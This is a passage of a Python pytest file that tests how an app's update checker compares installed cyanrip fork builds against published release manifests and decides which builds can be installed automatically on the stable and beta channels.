    assert offer.verdict == OFFER_UP_TO_DATE
    assert "unapproved" not in offer.detail
    assert not offer.can_install, "there is nothing to install when nothing is wrong"
    assert offer.auto_installable is False


def test_the_beta_channel_is_read_from_settings_not_guessed() -> None:
    """*"assume last most stable is good, then if beta flags are checked, look for
    those, but it should still be an autoupdate."*

    Both channels reach the same one-click path — the channel decides *which* build
    is the candidate, never *whether* the app may install it. That distinction is
    what keeps "opt into betas" from also meaning "opt into a weaker safety gate".
    """
    from platterpus.handshake_approval import APPROVED_BY_ROUND

    # The beta row carries OUR PIN, so `auto_installable` is decided by the same
    # predicate on both channels and the only variable left is the channel itself —
    # which is the property under test. (It used to carry `abc1234` with a closed
    # round, which made the assertion below pass for a build our record has never
    # approved; see `test_a_round_label_can_no_longer_authorise_an_install`.)
    manifest = _manifest(
        beta={
            "release_seq": 99,
            "commit": fork_source.FORK_PIN,
            "handshake_round": APPROVED_BY_ROUND,
            "round_closed": True,
        }
    )
    on_stable = evaluate_offer(manifest, CHANNEL_STABLE, installed_commit="c4d1a00")
    assert on_stable.verdict == OFFER_UP_TO_DATE, "stable must not see a beta row"

    on_beta = evaluate_offer(manifest, CHANNEL_BETA, installed_commit="c4d1a00")
    assert on_beta.verdict == OFFER_AVAILABLE
    assert on_beta.auto_installable is True
    assert on_beta.install_commit == fork_source.FORK_PIN
    assert "beta channel" in on_beta.detail, "a beta must say it is one"


def test_the_reported_situation_against_the_real_published_manifest() -> None:
    """**The maintainer's actual machine, replayed against the live document.**

    Reported 2026-08-17: *"things are not lining up, why are versions different, i
    cant update cyanrip fork directly, it says there are differences even if i do."*
    They were running `c4d1a00` — which is not a stray build at all, it is the
    fork's **current published stable release** (`release_seq: 16`) — while this
    Platterpus pins `ddf7ac3` (release 11, the build round 8 approved).

    The old answer was *"not one of the fork's numbered releases — a mid-round test
    pin, or a commit installed by hand"*, with an instruction to install a released
    build. Every clause of that was wrong about a published release, which is what
    made it unactionable rather than merely unhelpful.

    Asserted against `PUBLISHED_V2` — the fork's own file, not a fixture shaped to
    suit us — because *"am I answering from the artifact, or from my memory of the
    artifact?"* is the question this whole cycle turned on.
    """
    manifest = parse_manifest(json.dumps(PUBLISHED_V2))
    assert manifest is not None
    offer = evaluate_offer(manifest, CHANNEL_STABLE, installed_commit="c4d1a00")

    # They are on the newest published build, and that is said plainly.
    assert offer.verdict == OFFER_UP_TO_DATE
    assert "newest published" in offer.detail
    # AND on a build our record has not approved, which is the half that was
    # missing — and the half that explains the `unapproved` they kept seeing.
    assert "unapproved" in offer.detail
    assert fork_source.FORK_PIN in offer.detail
    # AND the remedy is offered rather than described. No commit to type.
    assert offer.install_commit == fork_source.FORK_PIN
    assert offer.auto_installable is True
    assert "--install-ripper" not in offer.detail


# --- Where a build sits in the sequence: TWO sources, and why one is not enough ---
#
# `FORK_RELEASE_SEQ_BY_PIN` is a hand-maintained map. That is unavoidable for builds
# the fork has moved past — our own pin `ddf7ac3` (release 11) is the head of no
# channel and so appears in no current manifest — but it is the WRONG only-source for
# builds newer than this Platterpus, because a map cannot list a release published
# after it shipped. The 2026-08-17 report is that failure: `c4d1a00` was the fork's
# current stable and our map had never heard of it, so the app called it a build with
# no story. Adding the commit to the map fixed that build. These tests are about the
# class, and specifically about the NEXT one.


def _future_release(commit: str, seq: int) -> dict[str, Any]:
    """A manifest naming a release we do not have, as the fork would publish it.

    Deliberately built from `PUBLISHED_V2` — their real document — with only the two
    fields that must change, so it stays their format rather than becoming ours.
    """
    document = json.loads(json.dumps(PUBLISHED_V2))
    for channel in ("stable", "beta"):
        document["channels"][channel]["commit"] = commit
        document["channels"][channel]["release_seq"] = seq
        document["channels"][channel]["install"] = (
            f"https://github.com/rmccann-hub/cyanrip/archive/{commit}.tar.gz"
        )
    return document


def test_a_release_published_after_us_is_placed_from_their_manifest() -> None:
    """The next release, which no map of ours can possibly list.

    `abc1234` is release 17 in this document and absent from
    `FORK_RELEASE_SEQ_BY_PIN` — the exact state `c4d1a00` was in on 2026-08-17, one
    release later. The answer must be "you are on the newest published build, and it
    is not the one we were verified against", NOT "this build is not one this
    Platterpus was verified against" with the first half missing.
    """
    future = _future_release("abc1234", 17)
    manifest = parse_manifest(json.dumps(future))
    assert manifest is not None
    # The floor for this test: the commit really is unknown to our own record, so the
    # answer below cannot have come from there.
    assert fork_source.release_seq_for_commit("abc1234") is None

    offer = evaluate_offer(manifest, CHANNEL_STABLE, installed_commit="abc1234")

    assert offer.verdict == OFFER_UP_TO_DATE, (
        "a user on the fork's newest published release is up to date for their "
        f"channel; got {offer.verdict!r} — {offer.detail!r}"
    )
    assert "release 17" in offer.detail
    assert "newest published" in offer.detail
    # And the half that explains the `unapproved` they will see on every rip.
    assert "unapproved" in offer.detail
    assert offer.install_commit == fork_source.FORK_PIN
    assert offer.auto_installable is True


def test_without_the_manifest_source_that_build_is_a_mismatch() -> None:
    """The non-triviality check: the test above passes *because* of the new source.

    Same commit, same channel, **no manifest** — the only difference is whether the
    fork's document is in hand. If this returned `up_to_date` too, the test above
    would be proving nothing about where the sequence came from.
    """
    offer = evaluate_offer(None, CHANNEL_STABLE, installed_commit="abc1234")
    assert offer.verdict == OFFER_MISMATCHED
    assert "release 17" not in offer.detail
    # Still useful offline, which is the reason the classification runs before the
    # network at all: it names the build to install without needing to look anything
    # up.
    assert offer.install_commit == fork_source.FORK_PIN
    assert offer.auto_installable is True


def test_the_mismatch_offer_says_not_yet_approved_in_the_glossarys_words() -> None:
    """It said every rip reports its ripper as 'unapproved', in quotes.

    The glossary (``docs/ux-design-principles.md`` → *Terms both projects use*)
    says *not yet approved* for a build no round has approved; found by the screen
    audit of 2026-12-04 (TASKS R264).
    """
    offer = evaluate_offer(None, CHANNEL_STABLE, installed_commit="abc1234")
    assert offer.verdict == OFFER_MISMATCHED
    assert "reports its ripper as not yet approved" in offer.detail
    assert "'unapproved'" not in offer.detail


def test_our_own_record_still_answers_with_no_manifest_at_all() -> None:
    """The first source has not been replaced by the second.

    `ddf7ac3` is release 11 in our record and in no current manifest. Offline, on the
    approved pin, the answer must be the reassuring one — and it must not depend on a
    document that no longer mentions the build.
    """
    offer = evaluate_offer(None, CHANNEL_STABLE, installed_commit=fork_source.FORK_PIN)
    assert offer.verdict == OFFER_NOT_DETERMINED
    assert "unreachable or unreadable" in offer.detail
    # NOT a mismatch: the build is ours, we simply could not check for a newer one.
    assert offer.verdict != OFFER_MISMATCHED
    assert offer.install_commit == ""


def test_a_session_test_pin_is_still_a_test_pin_even_if_the_manifest_names_it() -> None:
    """Order matters: the nominated session build outranks its sequence.

    A round's test pin can legitimately also be a published release. Telling an
    operator mid-session that their ripper is merely "up to date" would drop the fact
    that matters — that this build is what both projects agreed to gather evidence
    with — and `auto_installable` must stay False so nothing installs over it.
    """
    pinned_as_release = _future_release(fork_source.FORK_TEST_PIN, 99)
    manifest = parse_manifest(json.dumps(pinned_as_release))
    assert manifest is not None
    offer = evaluate_offer(
        manifest, CHANNEL_STABLE, installed_commit=fork_source.FORK_TEST_PIN
    )
    assert offer.verdict == OFFER_NOT_DETERMINED
    assert "trial build" in offer.detail
    assert offer.auto_installable is False


def test_a_build_ahead_of_the_channel_does_not_borrow_the_heads_version() -> None:
    """Beta build, stable channel: nothing newer on stable, and a different build.

    This is the state the new source makes reachable, and it is the one that could
    print a true-in-every-field, false-as-a-sentence answer: the head's *version*
    number rendered against the *installed* commit, described as being on the channel
    it is not on. `_up_to_date_offer` must say what is actually the case — nothing
    newer is published on this channel, and here is where each build sits.
    """
    document = json.loads(json.dumps(PUBLISHED_V2))
    # Stable stays at release 16 / `c4d1a00`; beta moves ahead to 17 / `abc1234`.
    document["channels"]["beta"]["commit"] = "abc1234"
    document["channels"]["beta"]["release_seq"] = 17
    document["channels"]["beta"]["version"] = "0.9.4-rc1+platterpus.7"
    document["channels"]["beta"]["install"] = (
        "https://github.com/rmccann-hub/cyanrip/archive/abc1234.tar.gz"
    )
    manifest = parse_manifest(json.dumps(document))
    assert manifest is not None
    stable_row = manifest.channel(CHANNEL_STABLE)
    assert stable_row is not None

    offer = evaluate_offer(manifest, CHANNEL_STABLE, installed_commit="abc1234")

    assert offer.verdict == OFFER_UP_TO_DATE
    # It must NOT claim the installed build is the newest published on stable.
    assert "newest published" not in offer.detail
    # Both positions stated, so the sentence is checkable by the person reading it.
    assert "release 17" in offer.detail
    assert f"release {stable_row.release_seq}" in offer.detail
    assert "abc1234" in offer.detail
    # And the head's version string is NOT paired with somebody else's commit.
    assert f"{stable_row.version} (abc1234)" not in offer.detail


def test_the_manifest_source_never_invents_a_sequence() -> None:
    """A commit no channel names gets no sequence from the manifest.

    The tri-state has to survive the new source: a second place to look is only an
    improvement if it still answers "I don't know" when it does not know. Asserted on
    the resolver directly as well as on the verdict, because the verdict could be
    right for another reason and this is the property that matters.
    """
    manifest = parse_manifest(json.dumps(PUBLISHED_V2))
    assert manifest is not None
    # The rows really are populated, so a `None` below is a refusal rather than an
    # empty document — the "can this check be satisfied by finding nothing?" floor.
    assert _seq_from_manifest("c4d1a00", manifest) == 16
    assert _seq_from_manifest("deadbee", manifest) is None
    assert _seq_from_manifest("deadbee", None) is None

    offer = evaluate_offer(manifest, CHANNEL_STABLE, installed_commit="deadbee")
    assert offer.verdict == OFFER_MISMATCHED
    assert offer.release is None


def test_a_rig_still_on_an_earlier_rounds_test_pin_is_told_it_is_retired(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Round 26's shape: no test pin of its own; `FORK_TEST_PIN` still held 21's.

    Read off the constant directly, the check told a rig on `3952c03` it was the
    session build and should not be replaced, while round 26 reviewed `df91ae7`
    (2026-09-24). It is retired, and says so; nothing installs over it on its own.
    """
    monkeypatch.setattr(fork_source, "PIN_UNDER_REVIEW", "df91ae7")
    monkeypatch.setattr(fork_source, "PIN_UNDER_REVIEW_ROUND", 26)
    monkeypatch.setattr(fork_source, "FORK_TEST_PIN", "3952c03")
    monkeypatch.setattr(fork_source, "FORK_TEST_PIN_ROUND", 21)
    offer = evaluate_offer(_manifest(), CHANNEL_STABLE, installed_commit="3952c03")
    assert "earlier round" in offer.detail and "retired" in offer.detail, offer.detail
    assert "expected" not in offer.detail.lower(), offer.detail
    assert offer.auto_installable is False


# --- The build under review on the other channel (2026-10-06) -------------------

#: The fork's manifest as it stood for round 30's closing run: `stable` at `.19`
#: (`174a134`), `beta` at `.20` (`5704062`), round 30 open. Their file, filed
#: byte for byte (tests/fixtures/README.md).
_MANIFEST_B62650D = (
    Path(__file__).parent / "fixtures" / "fork_release_manifest_b62650d.json"
)


@pytest.fixture
def round30_reviewing_20(monkeypatch: pytest.MonkeyPatch) -> RipperManifest:
    """The state the gap was found in, pinned so the test keeps its meaning after
    round 30 closes: round 30 reviewing `5704062`, `51cc789` approved."""
    monkeypatch.setattr(fork_source, "PIN_UNDER_REVIEW", "5704062")
    monkeypatch.setattr(fork_source, "PIN_UNDER_REVIEW_ROUND", 30)
    monkeypatch.setattr(fork_source, "FORK_PIN", "51cc789")
    manifest = parse_manifest(_MANIFEST_B62650D.read_text(encoding="utf-8"))
    assert manifest is not None
    stable, beta = manifest.channel(CHANNEL_STABLE), manifest.channel(CHANNEL_BETA)
    assert stable is not None and fork_source.same_commit(stable.commit, "174a134")
    assert beta is not None and fork_source.same_commit(beta.commit, "5704062")
    return manifest


def test_stable_up_to_date_names_the_build_under_review_on_beta(
    round30_reviewing_20: RipperManifest,
) -> None:
    """Regression (2026-10-06): on stable, `.19` read as up to date and nothing
    said that the round was reviewing `.20` on beta, the build the acceptance run
    refuses to start without. It now names it, where it is, and how to get it."""
    offer = evaluate_offer(
        round30_reviewing_20, CHANNEL_STABLE, installed_commit="174a134"
    )
    assert offer.verdict == OFFER_UP_TO_DATE
    assert "Handshake round 30 is reviewing" in offer.detail
    assert "5704062" in offer.detail
    assert "published on the fork's beta channel" in offer.detail
    assert "Change cyanrip build" in offer.detail
    assert "tick its beta box" in offer.detail
    # The in-app routes only: no command line for a person to type.
    assert "--install-ripper" not in offer.detail
    # What it offers to INSTALL is unchanged: the note informs, it does not act.
    assert offer.install_commit == fork_source.FORK_PIN


def test_the_note_is_absent_when_the_build_under_review_is_installed(
    round30_reviewing_20: RipperManifest,
) -> None:
    offer = evaluate_offer(
        round30_reviewing_20, CHANNEL_BETA, installed_commit="5704062"
    )
    assert "the acceptance test needs, so keep it" in offer.detail  # existing answer
    assert "Change cyanrip build" not in offer.detail


def test_the_note_is_absent_once_no_round_is_reviewing_a_build(
    round30_reviewing_20: RipperManifest, monkeypatch: pytest.MonkeyPatch
) -> None:
    """Once the approved pin and the pin under review coincide, no round is
    reviewing a build, and the stable check must not go on calling one under
    review. (Round 30 in fact closed on `174a134`, its declared pin; the pair here
    is constructed so the state is reached on purpose.)"""
    monkeypatch.setattr(fork_source, "FORK_PIN", "5704062")
    offer = evaluate_offer(
        round30_reviewing_20, CHANNEL_STABLE, installed_commit="174a134"
    )
    assert "is reviewing" not in offer.detail


# --- A build republished at a new number (2026-11-16) ----------------------------

#: The fork's manifest as it stood when round 41 opened: `beta` at `.33`
#: (`13bec0a`, release 45) and `stable` at `.32` (`edb73dd`), republished there as
#: release 44 by `cyanrip@f9fdd1a7`, while our map records `edb73dd` as 43, the
#: number it was first published at. Their file, filed byte for byte.
_MANIFEST_57CBF654 = (
    Path(__file__).parent / "fixtures" / "fork_release_manifest_57cbf654.json"
)


def test_a_republished_build_is_not_offered_to_the_rig_already_running_it() -> None:
    """Regression (2026-11-16): by number alone, a rig on `edb73dd` was told "a
    newer cyanrip build is published on the stable channel" and offered `edb73dd`,
    its own build, release 44 against its 43. A higher number for the same commit
    is the same build, so the answer is up to date, at the row's number."""
    manifest = parse_manifest(_MANIFEST_57CBF654.read_text(encoding="utf-8"))
    assert manifest is not None
    stable = manifest.channel(CHANNEL_STABLE)
    # Non-triviality: the state that tripped it, read off their file and our map.
    assert stable is not None and fork_source.same_commit(stable.commit, "edb73dd")
    assert stable.release_seq == 44
    assert fork_source.release_seq_for_commit("edb73dd") == 43
    assert manifest.newer_than(CHANNEL_STABLE, 43) is stable  # the trap is armed

    offer = evaluate_offer(manifest, CHANNEL_STABLE, installed_commit="edb73dd")
    assert offer.verdict == OFFER_UP_TO_DATE
    assert "newest published on the stable channel" in offer.detail
    assert "fork release 44" in offer.detail
    assert "A newer cyanrip build" not in offer.detail

    # The guard keys on the COMMIT: on beta the head is a different build, and it
    # is still offered as newer.
    on_beta = evaluate_offer(manifest, CHANNEL_BETA, installed_commit="edb73dd")
    assert on_beta.verdict == OFFER_AVAILABLE
    assert on_beta.release is not None
    assert fork_source.same_commit(on_beta.release.commit, "13bec0a")


# --- `.34` on beta, round 41 from its lap 3 (2026-11-16) ----------------------------

#: The fork's manifest as it stood when their round 41 lap 3 asked to review `.34`:
#: `beta` at `.34` (`fb28088`, release 46), `stable` at `.32` (`edb73dd`, release 44).
#: Their file, filed byte for byte from `cyanrip@d7385d18`.
_MANIFEST_D7385D18 = (
    Path(__file__).parent / "fixtures" / "fork_release_manifest_d7385d18.json"
)


def test_a_rig_on_dot33_is_offered_dot34_on_beta_and_dot34_is_current() -> None:
    """The release sequence recorded for `.34` is the one their manifest states,
    so a beta rig on `.33` (45) is offered `.34` (46), and one on `.34` is told it
    is current at release 46, not offered its own build."""
    manifest = parse_manifest(_MANIFEST_D7385D18.read_text(encoding="utf-8"))
    assert manifest is not None
    beta = manifest.channel(CHANNEL_BETA)
    assert beta is not None and fork_source.same_commit(beta.commit, "fb28088")
    assert beta.release_seq == fork_source.release_seq_for_commit("fb28088") == 46

    on_33 = evaluate_offer(manifest, CHANNEL_BETA, installed_commit="13bec0a")
    assert on_33.verdict == OFFER_AVAILABLE
    assert on_33.release is not None
    assert fork_source.same_commit(on_33.release.commit, "fb28088")

    on_34 = evaluate_offer(manifest, CHANNEL_BETA, installed_commit="fb28088")
    assert on_34.verdict == OFFER_UP_TO_DATE
    assert "fork release 46" in on_34.detail


# --- `.35` on beta, round 42 from its lap 1 (2026-11-23) ----------------------------

#: The fork's manifest as it stood when `.35` was published (2026-11-17, during
#: round 41), the build their round 42 lap 1 opens on: `beta` at `.35` (`1280aa4`,
#: release 47), `stable` at `.32` (`edb73dd`, release 44). Their file, filed byte
#: for byte from `cyanrip@d7dfec93`.
_MANIFEST_D7DFEC93 = (
    Path(__file__).parent / "fixtures" / "fork_release_manifest_d7dfec93.json"
)


def test_a_rig_on_dot34_is_offered_dot35_on_beta_and_dot35_is_current() -> None:
    """The release sequence recorded for `.35` is the one their manifest states,
    so a beta rig on `.34` (46) is offered `.35` (47), and one on `.35` is told it
    is current at release 47, not offered its own build."""
    manifest = parse_manifest(_MANIFEST_D7DFEC93.read_text(encoding="utf-8"))
    assert manifest is not None
    beta = manifest.channel(CHANNEL_BETA)
    assert beta is not None and fork_source.same_commit(beta.commit, "1280aa4")
    assert beta.release_seq == fork_source.release_seq_for_commit("1280aa4") == 47

    on_34 = evaluate_offer(manifest, CHANNEL_BETA, installed_commit="fb28088")
    assert on_34.verdict == OFFER_AVAILABLE
    assert on_34.release is not None
    assert fork_source.same_commit(on_34.release.commit, "1280aa4")

    on_35 = evaluate_offer(manifest, CHANNEL_BETA, installed_commit="1280aa4")
    assert on_35.verdict == OFFER_UP_TO_DATE
    assert "fork release 47" in on_35.detail


#: The manifest their tree held from 2026-12-27, the first whose STABLE head no closed
#: round had approved: both channels at `.41` (`178ed48`, release 60, round 48 open).
#: Their file, filed byte for byte from `cyanrip@0747e89a` (TASKS R458).
_MANIFEST_0747E89 = (
    Path(__file__).parent / "fixtures" / "fork_release_manifest_0747e89.json"
)


@pytest.mark.parametrize("channel", [CHANNEL_STABLE, CHANNEL_BETA])
def test_a_stable_build_no_round_has_approved_is_offered_as_exactly_that(
    channel: str, monkeypatch: pytest.MonkeyPatch
) -> None:
    """`.41` on stable while round 48 is open: offered, never as an approved build.

    Until then every build at the head of stable had been approved by a closed round,
    so nothing had shown what a person on the stable channel is told when one is not.
    The two constants are pinned to that day, because closing round 48 approves `.41`
    and the question is about the state before a close, not about this build.
    """
    monkeypatch.setattr(fork_source, "FORK_PIN", "9559c6f")
    monkeypatch.setattr(fork_source, "PIN_UNDER_REVIEW", "178ed48")
    monkeypatch.setattr(ripper_offer, "_approves_commit", lambda commit: False)
    manifest = parse_manifest(_MANIFEST_0747E89.read_text(encoding="utf-8"))
    assert manifest is not None
    head = manifest.channel(channel)
    assert head is not None and fork_source.same_commit(head.commit, "178ed48")
    assert head.release_seq == fork_source.release_seq_for_commit("178ed48") == 60
    assert head.round_closed is False

    offer = evaluate_offer(manifest, channel, installed_commit="9559c6f")
    assert offer.verdict == OFFER_AVAILABLE
    assert offer.would_be_unapproved is True
    assert offer.auto_installable is False, "an unapproved build is never one click"
    assert offer.installable_with_consent is True, "the acceptance run needs it"
    assert "is not approved yet" in offer.detail


def test_help_does_not_promise_that_a_stable_build_is_an_approved_one() -> None:
    """Help said *"Stable builds come from a closed handshake round"*; `.41` did not."""
    channel_help = USER_GUIDE.split("**cyanrip update channel**")[1].split("\n## ")[0]
    text = " ".join(channel_help.split())
    assert "Stable builds come from a closed" not in text
    assert "says whether this one is approved" in text
